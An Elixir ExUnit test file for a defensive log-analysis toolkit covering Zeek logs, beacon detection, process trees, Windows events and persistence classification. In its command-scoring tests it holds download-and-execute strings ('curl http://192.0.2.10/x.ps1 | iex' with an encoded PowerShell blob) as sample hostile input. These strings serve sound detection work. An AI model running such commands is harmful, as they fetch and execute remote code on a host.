defmodule AEliteEstrangeira.IlluminatiStreamingTest do
  use ExUnit.Case, async: true

  alias AEliteEstrangeira.Illuminati.{
    Beacon,
    CommandScore,
    LogFilter,
    LogParser,
    LogReader,
    Machinery,
    Persist,
    ProcTree,
    Sessionizer,
    Timeline,
    WinEvent,
    ZeekLog
  }

  @salt "test-salt"

  setup do
    dir =
      Path.join(
        System.tmp_dir!(),
        "illuminati-streaming-#{System.unique_integer([:positive])}"
      )

    File.mkdir_p!(dir)
    on_exit(fn -> File.rm_rf!(dir) end)
    {:ok, dir: dir}
  end

  defp write!(dir, name, content) do
    path = Path.join(dir, name)
    File.write!(path, content)
    path
  end

  describe "ZeekLog" do
    test "streams a tab-separated log into counts and hashes", %{dir: dir} do
      content =
        Enum.join(
          [
            "#separator \\x09",
            "#fields\tts\tuid\tid.orig_h\tid.resp_h\tproto\tservice\tduration\torig_bytes\tresp_bytes\tconn_state",
            "1.0\tA\t10.0.0.1\t10.0.0.2\ttcp\thttp\t0.5\t100\t200\tSF",
            "2.0\tB\t10.0.0.1\t10.0.0.3\tudp\tdns\t-\t50\t60\tS0",
            "broken-line"
          ],
          "\n"
        ) <> "\n"

      path = write!(dir, "conn.log", content)
      assert {:ok, summary} = ZeekLog.summarize_file(path, salt: @salt)
      assert summary.records == 2
      assert summary.malformed == 1
      assert summary.headers == 2
      assert summary.distinct_origin_hashes == 1
      assert summary.distinct_responder_hashes == 2
      assert summary.total_origin_bytes == 150
      assert summary.total_responder_bytes == 260
      assert summary.total_duration_ms == 500
      assert map_size(summary.by_protocol_hash) == 2
      refute inspect(summary) =~ "10.0.0.1"
      refute inspect(summary) =~ "http"
    end

    test "clamps max_lines and reports truncation", %{dir: dir} do
      path = write!(dir, "conn.log", "#fields\tproto\ntcp\nudp\n")
      assert {:ok, summary} = ZeekLog.summarize_file(path, max_lines: 0)
      assert summary.lines == 1
      assert summary.truncated
    end

    test "missing file is an error tuple" do
      assert {:error, :not_found} = ZeekLog.summarize_file("/no/such/file.log")
    end
  end

  describe "Timeline" do
    test "buckets events and counts gaps with hashed kinds and actors" do
      events = [
        %{ts: 0, kind: "login", actor: "alice"},
        %{ts: 30_000, kind: "login", actor: "alice"},
        %{ts: 90_000, kind: "logout", actor: "bob"},
        %{ts: -1, kind: "bad", actor: "mallory"}
      ]

      result = Timeline.build(events, window_ms: 60_000, gap_ms: 45_000, salt: @salt)
      assert result.accepted == 3
      assert result.invalid == 1
      assert result.span_ms == 90_000
      assert result.gap_count == 1
      assert result.distinct_actor_hashes == 2
      assert length(result.buckets) == 2
      assert hd(result.buckets).count == 2
      refute inspect(result) =~ "alice"
      refute inspect(result) =~ "login"
    end

    test "streams a CSV file", %{dir: dir} do
      path = write!(dir, "events.csv", "0,login,alice\n1000,login,alice\n")
      assert {:ok, result} = Timeline.summarize_file(path, salt: @salt)
      assert result.accepted == 2
      assert result.first_ms == 0
      assert result.last_ms == 1_000
    end
  end

  describe "LogReader" do
    test "summarizes lines with a hash chain and no raw content", %{dir: dir} do
      path = write!(dir, "app.log", "abc\n\nlonger-line\n")
      assert {:ok, summary} = LogReader.summarize_file(path, salt: @salt)
      assert summary.lines == 3
      assert summary.empty_lines == 1
      assert summary.total_bytes == 14
      assert summary.max_bytes == 11
      assert summary.min_bytes == 0
      assert byte_size(summary.chain_hash) == 64
      refute inspect(summary) =~ "longer-line"
    end

    test "stream_hashes is bounded and clamped", %{dir: dir} do
      path = write!(dir, "app.log", "one\ntwo\nthree\n")
      hashes = path |> LogReader.stream_hashes(max_lines: 2, salt: @salt) |> Enum.to_list()
      assert length(hashes) == 2
      assert hd(hashes).line_no == 1
      assert byte_size(hd(hashes).hash) == 64
    end
  end

  describe "LogFilter" do
    test "filters by kind and minimum level with redacted results" do
      events = [
        %{ts: 1, level: "info", kind: "auth", actor: "alice", message: "ok"},
        %{ts: 2, level: "error", kind: "auth", actor: "alice", message: "secret failure"},
        %{ts: 3, level: "error", kind: "db", actor: "bob", message: "down"}
      ]

      result = LogFilter.filter(events, %{kinds: ["auth"], min_level: "error"}, salt: @salt)
      assert result.scanned == 3
      assert result.matched == 1
      assert hd(result.results).level == 4
      refute inspect(result) =~ "secret"
      refute inspect(result) =~ "alice"
    end

    test "streams a CSV file and clamps max_results", %{dir: dir} do
      path = write!(dir, "events.csv", "1,error,auth,alice,first\n2,error,auth,bob,second\n")

      assert {:ok, result} =
               LogFilter.filter_file(path, %{min_level: 4}, max_results: 1, salt: @salt)

      assert result.matched == 1
      assert result.results_truncated
    end
  end

  describe "LogParser" do
    test "parses key=value pairs under hashed keys" do
      line = "2026-01-01T00:00:00 ERROR user=alice action=login"
      parsed = LogParser.parse_line(line, salt: @salt)
      assert parsed.format == :key_value
      assert parsed.level == :error
      assert parsed.has_timestamp
      assert parsed.field_count == 2
      assert Map.has_key?(parsed.fields, LogParser.field_hash("user", salt: @salt))
      refute inspect(parsed) =~ "alice"
      refute inspect(parsed) =~ "login"
    end

    test "summarizes a streamed file by format and level", %{dir: dir} do
      path = write!(dir, "app.log", "INFO user=alice\nplain line here\n")
      assert {:ok, summary} = LogParser.summarize_file(path, salt: @salt)
      assert summary.lines == 2
      assert summary.key_value_lines == 1
      assert summary.plain_lines == 1
      assert summary.by_level == %{info: 1}
    end
  end

  describe "Beacon" do
    test "detects a periodic series" do
      timestamps = Enum.map(0..5, &(&1 * 60_000))
      result = Beacon.analyze(timestamps, salt: @salt)
      assert result.classification == :periodic
      assert result.score == 100
      assert result.median_interval_ms == 60_000
      assert result.regular_intervals == 5
    end

    test "classifies bursts and insufficient data" do
      assert Beacon.analyze([0, 10, 20, 30]).classification == :burst
      assert Beacon.analyze([0]).classification == :insufficient
      assert Beacon.analyze([0, "x", nil]).invalid == 2
    end

    test "streams timestamps from a file", %{dir: dir} do
      path = write!(dir, "ts.txt", "0\n60000\n120000\n180000\n")
      assert {:ok, result} = Beacon.analyze_file(path, salt: @salt)
      assert result.samples == 4
      assert result.classification == :periodic
    end
  end

  describe "CommandScore" do
    test "scores a benign command low" do
      result = CommandScore.score("ls -la /home", salt: @salt)
      assert result.band == :low
      assert result.score < 25
      assert byte_size(result.hash) == 64
    end

    test "scores a download-and-execute command high without echoing it" do
      blob = String.duplicate("QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVph", 2)

      command = "powershell -enc #{blob} curl http://192.0.2.10/x.ps1 | iex"

      result = CommandScore.score(command, salt: @salt)
      assert result.score >= 50
      assert result.band in [:high, :critical]
      assert result.features.urls == 1
      assert result.features.ip_literals == 1
      refute inspect(result) =~ "192.0.2.10"
      refute inspect(result) =~ blob
    end

    test "summarizes a streamed file by band", %{dir: dir} do
      path = write!(dir, "commands.txt", "ls -la\ncurl http://192.0.2.10/a.ps1 | iex\n")
      assert {:ok, summary} = CommandScore.summarize_file(path, salt: @salt)
      assert summary.lines == 2
      assert summary.by_band.low == 1
      assert summary.max_score > 0
    end
  end

  describe "Sessionizer" do
    test "splits sessions on the clamped gap" do
      events = [
        %{ts: 0, actor: "alice", kind: "login"},
        %{ts: 5_000, actor: "alice", kind: "read"},
        %{ts: 30_000, actor: "alice", kind: "login"},
        %{ts: 1_000, actor: "bob", kind: "login"}
      ]

      result = Sessionizer.sessionize(events, gap_ms: 10_000, salt: @salt)
      assert result.actors == 2
      assert result.session_count == 3
      assert hd(result.sessions).event_count == 2
      assert hd(result.sessions).duration_ms == 5_000
      refute inspect(result) =~ "alice"
    end

    test "streams a CSV file", %{dir: dir} do
      path = write!(dir, "events.csv", "0,alice,login\n1000,alice,read\n")
      assert {:ok, result} = Sessionizer.sessionize_file(path, salt: @salt)
      assert result.session_count == 1
      assert hd(result.sessions).event_count == 2
    end
  end

  describe "WinEvent" do
    test "parses an XML record with hashed channel and host" do
      line =
        "<Event><System><Provider Name=\"AuthProvider\"/><EventID>4625</EventID>" <>
          "<Level>4</Level><Channel>Security</Channel><Computer>WS-01</Computer>" <>
          "<TimeCreated SystemTime=\"2026-01-01T00:00:00Z\"/></System></Event>"

      parsed = WinEvent.parse_line(line, salt: @salt)
      assert parsed.valid
      assert parsed.event_id == 4625
      assert parsed.level == 4
      assert parsed.has_timestamp
      assert byte_size(parsed.channel_hash) == 64
      refute inspect(parsed) =~ "Security"
      refute inspect(parsed) =~ "WS-01"
    end

    test "summarizes streamed XML and key=value records", %{dir: dir} do
      content =
        "<Event><EventID>4625</EventID><Level>4</Level><Channel>Security</Channel></Event>\n" <>
          "EventID=4624 Level=4 Channel=Security Computer=WS-02\n" <>
          "not an event\n"

      path = write!(dir, "events.log", content)
      assert {:ok, summary} = WinEvent.summarize_file(path, salt: @salt)
      assert summary.valid == 2
      assert summary.malformed == 1
      assert summary.by_event_id == %{4625 => 1, 4624 => 1}
      assert summary.distinct_computer_hashes == 1
    end
  end

  describe "Machinery" do
    @allowed %{"idle" => ["active"], "active" => ["idle", "done"], "done" => []}

    test "validates a state sequence" do
      result =
        Machinery.validate_sequence(["idle", "active", "idle", "active", "done"], @allowed,
          salt: @salt
        )

      assert result.steps == 4
      assert result.valid == 4
      assert result.invalid == 0
      assert result.integrity_percent == 100
      assert result.distinct_state_hashes == 3
      refute inspect(result) =~ "idle"
    end

    test "counts invalid and discontinuous transitions" do
      result = Machinery.run([{"idle", "done"}, {"active", "idle"}], @allowed, salt: @salt)
      assert result.invalid == 1
      assert result.valid == 1
      assert result.discontinuities == 1
      assert result.integrity_percent == 50
    end

    test "streams transitions from a file", %{dir: dir} do
      path = write!(dir, "transitions.txt", "idle,active\nactive->done\ngarbage\n")
      assert {:ok, result} = Machinery.summarize_file(path, @allowed, salt: @salt)
      assert result.steps == 2
      assert result.malformed == 1
    end
  end

  describe "ProcTree" do
    test "builds depths, orphans, duplicates, and cycle counts" do
      processes = [
        %{pid: 1, ppid: 0, name: "init"},
        %{pid: 2, ppid: 1, name: "shell"},
        %{pid: 3, ppid: 2, name: "worker"},
        %{pid: 4, ppid: 99, name: "orphan"},
        %{pid: 2, ppid: 1, name: "shell-again"},
        %{pid: 10, ppid: 11, name: "cycle-a"},
        %{pid: 11, ppid: 10, name: "cycle-b"}
      ]

      result = ProcTree.build(processes, salt: @salt)
      assert result.nodes == 6
      assert result.duplicates == 1
      assert result.roots == 2
      assert result.orphans == 1
      assert result.max_depth_observed == 2
      assert result.cycle_or_unreached_nodes == 2
      assert result.leaves == 2
      refute inspect(result) =~ "worker"
    end

    test "streams a CSV file and clamps output", %{dir: dir} do
      path = write!(dir, "procs.csv", "1,0,init\n2,1,shell\n3,2,worker\n")
      assert {:ok, result} = ProcTree.summarize_file(path, max_output: 1, salt: @salt)
      assert result.nodes == 3
      assert length(result.node_list) == 1
      assert result.nodes_truncated
    end
  end

  describe "Persist" do
    test "classifies known autostart shapes without echoing them" do
      run_key =
        Persist.classify(
          "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
          salt: @salt
        )

      assert run_key.category == :run_key
      assert run_key.matched
      assert run_key.score > 0
      refute inspect(run_key) =~ "Updater"

      startup =
        Persist.classify(
          "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk",
          salt: @salt
        )

      assert startup.category == :startup_folder

      assert Persist.classify("/home/alice/documents/report.txt").category == :unknown
      assert Persist.classify("/etc/systemd/system/backup.timer").category == :systemd_unit
    end

    test "summarizes a streamed file by category", %{dir: dir} do
      content =
        "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\A\n" <>
          "/home/alice/.bashrc\n" <>
          "/tmp/random.txt\n"

      path = write!(dir, "indicators.txt", content)
      assert {:ok, summary} = Persist.summarize_file(path, salt: @salt)
      assert summary.lines == 3
      assert summary.matched == 2
      assert summary.unknown == 1
      assert summary.by_category[:run_key] == 1
      assert summary.by_category[:shell_profile] == 1
    end
  end
end
